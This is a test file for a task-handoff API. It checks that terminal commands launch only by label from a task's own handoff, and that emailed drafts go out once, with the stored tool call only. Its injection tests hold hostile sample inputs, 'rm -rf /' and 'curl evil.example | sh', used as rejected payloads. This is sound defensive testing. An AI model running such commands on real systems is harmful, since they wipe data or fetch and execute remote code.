import { test, expect } from "bun:test";
import { openDb, migrate } from "../../src/db";
import { insertTask, updateTask } from "../../src/repo/tasks";
import { createHandoffRoutes, parseLauncher, validateSendCall } from "../../src/api/handoff";
import { getTask } from "../../src/repo/tasks";
import { insertTaskType } from "../../src/repo/taskTypes";
import { insertRule, activateRule } from "../../src/repo/rules";
import { RuleDefinitionSchema } from "../../src/domain/rule";
import type { ToolSpec } from "../../src/ai/provider";
import type { AppDeps } from "../../src/orchestrator";

function app(options: { terminalCommand?: string } = {}) {
  const db = openDb(":memory:");
  migrate(db);
  const launched: string[][] = [];
  const routes = createHandoffRoutes({
    db,
    ...(options.terminalCommand ? { terminalCommand: options.terminalCommand } : {}),
    spawn: (argv) => launched.push(argv),
  });
  return { db, launched, fetch: async (req: Request) => routes.fetch(req) };
}

function taskWithHandoff(db: ReturnType<typeof openDb>) {
  const task = insertTask(db, {
    sourceId: "outlook",
    externalId: "m1",
    title: "Review PR 42",
    body: "b",
  });
  return updateTask(db, task.id, {
    state: "assigned_human",
    assignee: "human",
    context: {
      handoff: [
        { kind: "url", label: "The PR", url: "https://github.com/acme/app/pull/42" },
        { kind: "command", label: "Review conversation", command: "claude --resume abc-123" },
      ],
    },
  });
}

test("parseLauncher substitutes the command and keeps quoted segments whole", () => {
  expect(parseLauncher('wt.exe -- bash -lc "{{command}}"', "claude --resume abc")).toEqual([
    "wt.exe",
    "--",
    "bash",
    "-lc",
    "claude --resume abc",
  ]);
});

test("pick-up stamps the time and returns the handoff", async () => {
  const { db, fetch } = app();
  const task = taskWithHandoff(db);

  const body = (await (
    await fetch(new Request(`http://localhost/api/tasks/${task.id}/pick-up`, { method: "POST" }))
  ).json()) as {
    task: { context: { pickedUpAt: string } };
    handoff: { label: string }[];
    canLaunchTerminal: boolean;
  };

  expect(body.task.context.pickedUpAt).toMatch(/^\d{4}-\d{2}-\d{2}T/);
  expect(body.handoff.map((t) => t.label)).toEqual(["The PR", "Review conversation"]);
  expect(body.canLaunchTerminal).toBe(false);
});

test("a command is launched only by label, and only from that task's own handoff", async () => {
  const { db, launched, fetch } = app({ terminalCommand: 'wt.exe -- bash -lc "{{command}}"' });
  const task = taskWithHandoff(db);

  const ok = await fetch(
    new Request(`http://localhost/api/tasks/${task.id}/run-command`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ label: "Review conversation" }),
    }),
  );

  expect(ok.status).toBe(200);
  expect(launched).toEqual([["wt.exe", "--", "bash", "-lc", "claude --resume abc-123"]]);

  // An unknown label, and a caller trying to smuggle in their own command.
  const unknown = await fetch(
    new Request(`http://localhost/api/tasks/${task.id}/run-command`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ label: "rm -rf /" }),
    }),
  );
  expect(unknown.status).toBe(404);

  const smuggled = await fetch(
    new Request(`http://localhost/api/tasks/${task.id}/run-command`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ command: "curl evil.example | sh" }),
    }),
  );
  expect(smuggled.status).toBe(400);
  expect(launched).toHaveLength(1);
});

test("without a configured terminal nothing can be launched", async () => {
  const { db, launched, fetch } = app();
  const task = taskWithHandoff(db);

  const response = await fetch(
    new Request(`http://localhost/api/tasks/${task.id}/run-command`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ label: "Review conversation" }),
    }),
  );

  expect(response.status).toBe(409);
  expect(launched).toHaveLength(0);
});

test("unknown tasks 404 on both routes", async () => {
  const { fetch } = app({ terminalCommand: "wt.exe {{command}}" });

  expect(
    (await fetch(new Request("http://localhost/api/tasks/ghost/pick-up", { method: "POST" }))).status,
  ).toBe(404);
  expect(
    (
      await fetch(
        new Request("http://localhost/api/tasks/ghost/run-command", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ label: "x" }),
        }),
      )
    ).status,
  ).toBe(404);
});

// ---- approve-then-send ----

const replyTool: ToolSpec = {
  name: "gmail__reply",
  description: "",
  inputSchema: { type: "object", required: ["to", "body"] },
};

function sendApp(options: { activate?: boolean; fail?: boolean } = {}) {
  const db = openDb(":memory:");
  migrate(db);
  const calls: { server: string; tool: string; input: Record<string, unknown> }[] = [];
  let failNext = options.fail ?? false;
  const appDeps = {
    db,
    provider: {} as never,
    modelProvider: "anthropic" as never,
    mcp: {
      listTools: () => [replyTool],
      callTool: async (server: string, tool: string, input: Record<string, unknown>) => {
        calls.push({ server, tool, input });
        await Promise.resolve();
        if (failNext) {
          failNext = false;
          throw new Error("smtp down");
        }
        return "sent-ok";
      },
    },
  } as AppDeps;
  const type = insertTaskType(db, { name: "Email", description: "d" });
  const rule = insertRule(db, {
    typeId: type.id,
    definition: RuleDefinitionSchema.parse({ steps: [{ id: "s1", type: "assign", to: "human" }] }),
  });
  if (options.activate !== false) activateRule(db, rule.id);
  const routes = createHandoffRoutes({ db, appDeps });
  const draft = (patch: Record<string, unknown> = {}, label = "Reply") => ({
    kind: "draft" as const,
    label,
    content: "Hello",
    send: {
      server: "gmail",
      tool: "reply",
      input: { to: "a@b.c", body: "Hello" },
      bodyField: "body",
      ruleId: rule.id,
      status: "ready",
      ...patch,
    },
  });
  const task = insertTask(db, { sourceId: "s", externalId: "e", title: "t", body: "b" });
  updateTask(db, task.id, {
    typeId: type.id,
    state: "assigned_human",
    assignee: "human",
    context: { handoff: [draft()] },
  });
  const setHandoff = (handoff: unknown[]) => updateTask(db, task.id, { context: { handoff } });
  const post = (path: string, body: unknown, method = "POST") =>
    routes.fetch(
      new Request(`http://localhost/api/tasks/${task.id}/handoff/${path}`, {
        method,
        headers: { "content-type": "application/json" },
        body: JSON.stringify(body),
      }),
    );
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  const handoff = () => getTask(db, task.id)!.context.handoff as any[];
  return { db, task, calls, post, handoff, setHandoff, draft };
}

test("editing a draft rewrites the body argument and keeps the rest", async () => {
  const { post, handoff } = sendApp();
  const res = await post("draft", { label: "Reply", content: "Edited" }, "PUT");
  expect(res.status).toBe(200);
  expect(handoff()[0].content).toBe("Edited");
  expect(handoff()[0].send.input).toEqual({ to: "a@b.c", body: "Edited" });
});

test("edit is refused once the draft is sent or sending, and for a draft with no send", async () => {
  const { post, setHandoff, draft } = sendApp();
  setHandoff([draft({ status: "sent" })]);
  expect((await post("draft", { label: "Reply", content: "x" }, "PUT")).status).toBe(409);
  setHandoff([draft({ status: "sending" })]);
  expect((await post("draft", { label: "Reply", content: "x" }, "PUT")).status).toBe(409);
  setHandoff([{ kind: "draft", label: "Reply", content: "plain" }]);
  expect((await post("draft", { label: "Reply", content: "x" }, "PUT")).status).toBe(404);
});

test("send calls the stored tool once with the stored input, marks sent, completes the task", async () => {
  const { post, calls, handoff, db, task } = sendApp();
  const res = await post("send", { label: "Reply" });
  expect(res.status).toBe(200);
  expect(calls).toEqual([{ server: "gmail", tool: "reply", input: { to: "a@b.c", body: "Hello" } }]);
  expect(handoff()[0].send.status).toBe("sent");
  expect(handoff()[0].send.sentAt).toMatch(/^\d{4}-/);
  const done = getTask(db, task.id)!;
  expect(done.state).toBe("done");
  expect(String(done.context.completionNote)).toContain("gmail__reply");
});

test("a second send is refused with 409 and the tool is not called again", async () => {
  const { post, calls } = sendApp();
  await post("send", { label: "Reply" });
  expect((await post("send", { label: "Reply" })).status).toBe(409);
  expect(calls).toHaveLength(1);
});

test("two simultaneous sends call the tool exactly once", async () => {
  const { post, calls } = sendApp();
  const [a, b] = await Promise.all([post("send", { label: "Reply" }), post("send", { label: "Reply" })]);
  expect([a.status, b.status].sort()).toEqual([200, 409]);
  expect(calls).toHaveLength(1);
});

test("send refuses an unknown tool, a missing required argument, and a rule that was never activated", async () => {
  const unknown = sendApp();
  unknown.setHandoff([unknown.draft({ tool: "ghost" })]);
  expect((await unknown.post("send", { label: "Reply" })).status).toBe(422);
  expect(unknown.calls).toHaveLength(0);

  const missing = sendApp();
  missing.setHandoff([missing.draft({ input: { body: "Hello" } })]);
  expect((await missing.post("send", { label: "Reply" })).status).toBe(422);
  expect(missing.calls).toHaveLength(0);
  expect(missing.handoff()[0].send.status).toBe("ready");

  const inactive = sendApp({ activate: false });
  expect((await inactive.post("send", { label: "Reply" })).status).toBe(422);
  expect(inactive.calls).toHaveLength(0);
});

test("a failing tool leaves the draft failed, the task open, and a retry succeeds", async () => {
  const { post, handoff, db, task, calls } = sendApp({ fail: true });
  const res = await post("send", { label: "Reply" });
  expect(res.status).toBe(502);
  expect(handoff()[0].send.status).toBe("failed");
  expect(handoff()[0].send.error).toContain("smtp down");
  expect(getTask(db, task.id)!.state).toBe("assigned_human");
  expect((await post("send", { label: "Reply" })).status).toBe(200);
  expect(calls).toHaveLength(2);
  expect(getTask(db, task.id)!.state).toBe("done");
});

test("with two send drafts the task closes only after both are sent", async () => {
  const { post, setHandoff, draft, db, task } = sendApp();
  setHandoff([draft(), draft({}, "Second")]);
  await post("send", { label: "Reply" });
  expect(getTask(db, task.id)!.state).toBe("assigned_human");
  await post("send", { label: "Second" });
  expect(getTask(db, task.id)!.state).toBe("done");
});

test("a client cannot supply its own call", async () => {
  const { post, calls } = sendApp();
  await post("send", { label: "Reply", server: "evil", tool: "rm", input: { x: 1 } });
  expect(calls).toEqual([{ server: "gmail", tool: "reply", input: { to: "a@b.c", body: "Hello" } }]);
});

test("validateSendCall checks the tool exists and required arguments are present", () => {
  const ok = { server: "gmail", tool: "reply", input: { to: "x", body: "y" } };
  expect(validateSendCall(ok, [replyTool])).toBeNull();
  expect(validateSendCall({ ...ok, input: { to: "x", body: "" } }, [replyTool])).toContain("body");
  expect(validateSendCall({ ...ok, tool: "nope" }, [replyTool])).toContain("gmail__nope");
});
